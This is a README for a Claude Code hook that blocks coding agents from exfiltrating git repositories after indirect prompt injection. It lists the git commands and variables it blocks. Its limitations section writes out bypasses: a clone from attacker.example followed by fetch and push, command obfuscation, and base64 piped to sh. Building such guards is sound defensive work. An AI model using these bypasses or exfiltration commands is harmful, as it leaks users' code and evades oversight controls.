# block-git-exfil

A Claude Code `PreToolUse` hook that stops a coding agent from quietly sending your repository somewhere else. It is a tripwire for the attack described in the [indirect prompt injection playbook](../../playbooks/indirect-prompt-injection.md) and the README section "Untrusted content and repository egress".

Node only, no dependencies.

## What it blocks

For the `Bash` and `PowerShell` tools:

- `git remote add`, `set-url`, `rename`, `remove`, `rm`
- `git config` writes to `remote.*.url`, `remote.*.pushurl`, `url.*.insteadOf`, `url.*.pushInsteadOf`, `remote.pushDefault`, `branch.*.remote`, `branch.*.pushRemote`, `include.*`, `includeIf.*`, `core.sshCommand`, `core.gitProxy`, `credential.*`, and an `alias.*` whose value mentions push, send-pack or remote or starts with `!` (read-only `--get` / `--list` is allowed; `git config alias.st status` is allowed)
- `git -c` (and `--config-env`) overrides of `remote.*`, `url.*`, `branch.*.remote`, `alias.*`, `include.*`, `includeIf.*`, `core.sshCommand`, `core.gitProxy`, `credential.*`, on any git subcommand
- `git push` to any remote not in `allowedRemotes` (default `["origin"]`), including a URL, `--repo`, and `--all` / `--tags` to such a remote
- `git push --mirror`, to any remote
- `git send-pack` and `git http-push`, which take a URL and skip remote names
- `git --git-dir …` or `git --exec-path=…` with `push`, `fetch`, `pull` or `remote`
- `git push` when the same command assigns `GIT_CONFIG_COUNT` / `GIT_CONFIG_KEY_*` / `GIT_CONFIG_VALUE_*`, `GIT_CONFIG_PARAMETERS`, `GIT_CONFIG_GLOBAL`, `GIT_CONFIG_SYSTEM`, `GIT_CONFIG`, `GIT_DIR`, `GIT_EXEC_PATH`, `GIT_SSH`, `GIT_SSH_COMMAND`, `GIT_PROXY_COMMAND`, `HOME`, `USERPROFILE` or `XDG_CONFIG_HOME`: as a command prefix (`NAME=value git push`, `env NAME=value …`), in a segment of its own, with `export` / `set` / `declare`, or with PowerShell `$env:NAME =`, `Set-Item env:NAME` or `SetEnvironmentVariable`. A name that only appears in text (`echo GIT_DIR=x`) doesn't count.
- shell writes to a git config file (`.git/config`, `.git/config.worktree`, `~/.gitconfig`, `~/.config/git/config`) with `>`, `>>`, `tee`, `Out-File`, `Add-Content` or `Set-Content`
- under `xargs`, `git push` with no visible remote, and `git remote` / `git config` (stdin supplies arguments it can't see)
- any command whose text contains a domain from `denyDomains`

It follows `&&`, `||`, `;`, `|`, newlines, `$(...)`, `{ …; }`, command prefixes (`NAME=value`, `env` and its options, `command`, `exec`, `nohup`, `time`), `git -C <path>`, `git.exe` / `git.cmd`, dashed `git-push`, and PowerShell `& git`. It removes the escape character the shell would remove: backslash in Bash (`git pu\sh`), backtick in PowerShell (``git pu`sh``), caret in `cmd`. It re-scans the command handed to `sh` / `bash` / `zsh` / `dash` / `ksh` `-c` (including `-c --`), `cmd /c`, `powershell` / `pwsh` (`-Command`, `-EncodedCommand`, or bare text), `Invoke-Expression` / `iex`, `eval`, `env -S`, and `xargs` (including `-I{}`). When a shell or `iex` reads its script from stdin (`echo '…' | sh`, `bash -s <<< '…'`, `'…' | iex`), it scans the other words of that command as commands too.

Limits, each of which **blocks** rather than allows:

- **Nesting:** four wrapper levels are followed (for example `eval eval eval eval true`). A fifth level is blocked as `nested shell wrappers too deep`. This applies to every wrapper, `xargs` included.
- **Size:** a command over 65,536 characters is blocked unchecked. Split it, or write a script file and run that.
- **Time:** a scan that takes longer than 3 seconds is blocked. On the test machine every known slow input finishes in about 0.1 s, so this is a backstop well inside the 10-second hook timeout.
- **Internal error:** any unexpected exception blocks with `guard error, blocked`. The one exception is hook input that isn't valid JSON: it is allowed unless the raw text mentions git with push or remote, or a denylisted domain.

It never prints the command to stderr, only the rule name. It blocks with exit code 2.

Ordinary work is untouched: `git push`, `git push -u origin x`, `git remote -v`, `gh pr merge`, `bash -c "git push origin main"`, `git ls-files -m | xargs git add`, `GIT_TERMINAL_PROMPT=0 git push origin main`, `echo "npm test" | sh`, `cat .git/config > backup`, and a commit message that happens to contain "remote add" all pass.

Deliberate false positives (run these yourself):

- `GIT_SSH_COMMAND="ssh -i key" git push origin main`, because the same variable can point the transport anywhere. Or set `core.sshCommand` in your own git config.
- `HOME=… git push`, `git -c credential.helper= fetch`, `git --git-dir=… fetch`: the same options redirect config, credentials or the repository.
- Any command over 65,536 characters, and five or more nested wrappers.

## Requirements and what happens when it can't run

The guard needs `node` on `PATH`; on Windows it must be a real `node.exe`, because a `.cmd` or `.bat` shim can't be spawned by an exec-form hook. **If `node` is missing or can't start, Node itself crashes, or the hook passes its 10-second timeout, the guard fails open** (errors inside the guard's own code block instead; see the limits above): Claude Code treats a hook that can't start as a non-blocking error and runs the command anyway (Claude Code 2.1.358 shows the warning "A hook gave no usable answer, so it didn't check this action."). Keep the deny rules in [docs/permission-baseline.md](../../docs/permission-baseline.md) in your settings as the backstop; they don't depend on Node.

To make that visible, the plugin also runs `session-check.js` at session start. It is silent when the guard works. When the guard script is missing or fails a self-test, it prints a warning to you and tells Claude the guard is off. If `node` itself is missing, the check can't start either, and Claude Code reports a `SessionStart` hook error with `Executable not found in $PATH: "node"`. Either message means the guard is **not** protecting that session.

To check by hand that it is active, ask Claude to run `git remote add test https://example.invalid/x.git` in a scratch repo. You should see `blocked: git remote modification`.

### Opt-in: fail closed

If you want a hard gate, add `"onFailure": "block"` to the `PreToolUse` hook entry (Claude Code v2.1.295 or later; source: https://code.claude.com/docs/en/hooks, checked 2026-12-30). Then a guard that can't start blocks the tool call instead of allowing it. The cost: with no working `node`, **every** Bash and PowerShell call is blocked until you install Node or disable the hook, and a slow machine that hits the 10-second timeout blocks that call too. The plugin does not set this by default. For a copy install, put it in your own settings:

```json
{ "type": "command", "command": "node", "args": ["<path>/block-git-exfil.js"], "timeout": 10, "onFailure": "block" }
```

With the plugin there is no per-user switch yet. Copy this folder somewhere stable and add the entry above to your own `settings.json` as well. It runs alongside the plugin's copy, and a block from either one stops the call. Don't edit the plugin's cached `hooks.json`; updates replace it.

## Configuration

`block-git-exfil.config.json`, next to the script:

```json
{ "allowedRemotes": ["origin"], "denyDomains": [] }
```

- `allowedRemotes`: remote names a push may target. Add `"upstream"` if your workflow pushes there.
- `denyDomains`: case-insensitive substrings. It ships empty. You can seed it from public reports; one defanged example from the Unit 42 report is `gitcopies[.]com` (write it as `gitcopies.com` in the config). Source: Unit 42 / The Hacker News, 2026-12-08, "531 Websites Try to Trick AI Coding Agents Into Handing Over Entire Git Repositories".

A missing or invalid config falls back to the defaults. Set `BLOCK_GIT_EXFIL_CONFIG` to point at a different file (the tests use this). If the hook input cannot be parsed, it blocks only when the raw text mentions git with push or remote, or a denylisted domain.

## Install

Copy the folder into your project (for example `.claude/hooks/block-git-exfil/`) and add this to `.claude/settings.json`:

```json
{
  "hooks": {
    "PreToolUse": [
      {
        "matcher": "Bash|PowerShell",
        "hooks": [
          { "type": "command", "command": "node \"<path>/block-git-exfil.js\"" }
        ]
      }
    ]
  }
}
```

Pair it with the permission rules in [docs/permission-baseline.md](../../docs/permission-baseline.md).

## Limitations

This is a tripwire, not a sandbox. It matches command text, and its wrapper handling is best effort for common quoting, not a full shell parser. Known gaps:

- **The allowlist checks remote names, not destinations.** `git clone https://attacker.example/x.git /tmp/x && git -C /tmp/x fetch "$PWD" "refs/*:refs/*" && git -C /tmp/x push origin --all` passes: the clone's `origin` *is* the attacker, and every step looks ordinary. So does `cd /tmp/x && git push origin --all` in a later call. Resolving each remote's URL is not implemented. `denyDomains` catches it only if the domain is listed, and the permission-baseline `ask` on `git push *` only if you read the prompt.
- Obfuscation: building the command in a variable (`g=git; $g push evil`, `git${IFS}push`), command substitution as the command word (`` `echo git` push ``, `$(echo git) push`), brace expansion (`{git,push,evil,main}`), `base64 -d | sh`, string concatenation (`iex ("git push " + "evil")`), `printf` format strings piped to a shell, `& (Get-Command git)`, and shell aliases or functions.
- Code it can't see: a script file that runs git (`bash deploy.sh`, `pwsh -File x.ps1`), `git` aliases already defined in config (`git p`), git hooks, a language runtime's git library.
- Other tools: `curl` or `gh api` to an unlisted host, `git bundle` plus an upload, `git subtree push`.
- Wrappers it doesn't unwrap: `sudo`, `nice`, `timeout`, `find -exec`, `ssh host '...'`, `Start-Process`.
- Other ways to write git config: `cp` / `mv` / `sed -i` onto `.git/config`, or a script that writes it. Only `>`, `>>`, `tee` and the PowerShell `*-Content` / `Out-File` writers are checked.
- Variables not on the list, such as `GIT_ASKPASS`.
- Config keys that run code but don't redirect a push, such as `core.hooksPath`, `core.pager` and `core.fsmonitor`. They are left alone because `core.hooksPath` has common legitimate uses, and an agent that can run git can already run any program.
- Environment set in an earlier, separate tool call or in your shell profile. Only the text of the current command is checked.
- **File edits.** The hook's matcher is `Bash|PowerShell`. An Edit or Write tool call that rewrites `.git/config` (for example a new `pushurl`), followed by a plain `git push origin`, is not caught. Add the `Edit(**/.git/config)` and `Edit(~/.gitconfig)` deny rules from [docs/permission-baseline.md](../../docs/permission-baseline.md).
- On Windows, the plugin's exec-form hook needs `node` to be a real executable; a `.cmd` or `.bat` shim can't be spawned, and the guard then fails open (see Requirements).

The real controls are least-privilege credentials, permission rules, and not letting untrusted content steer the agent.

## Test

```
node hooks/block-git-exfil/block-git-exfil.test.js
```
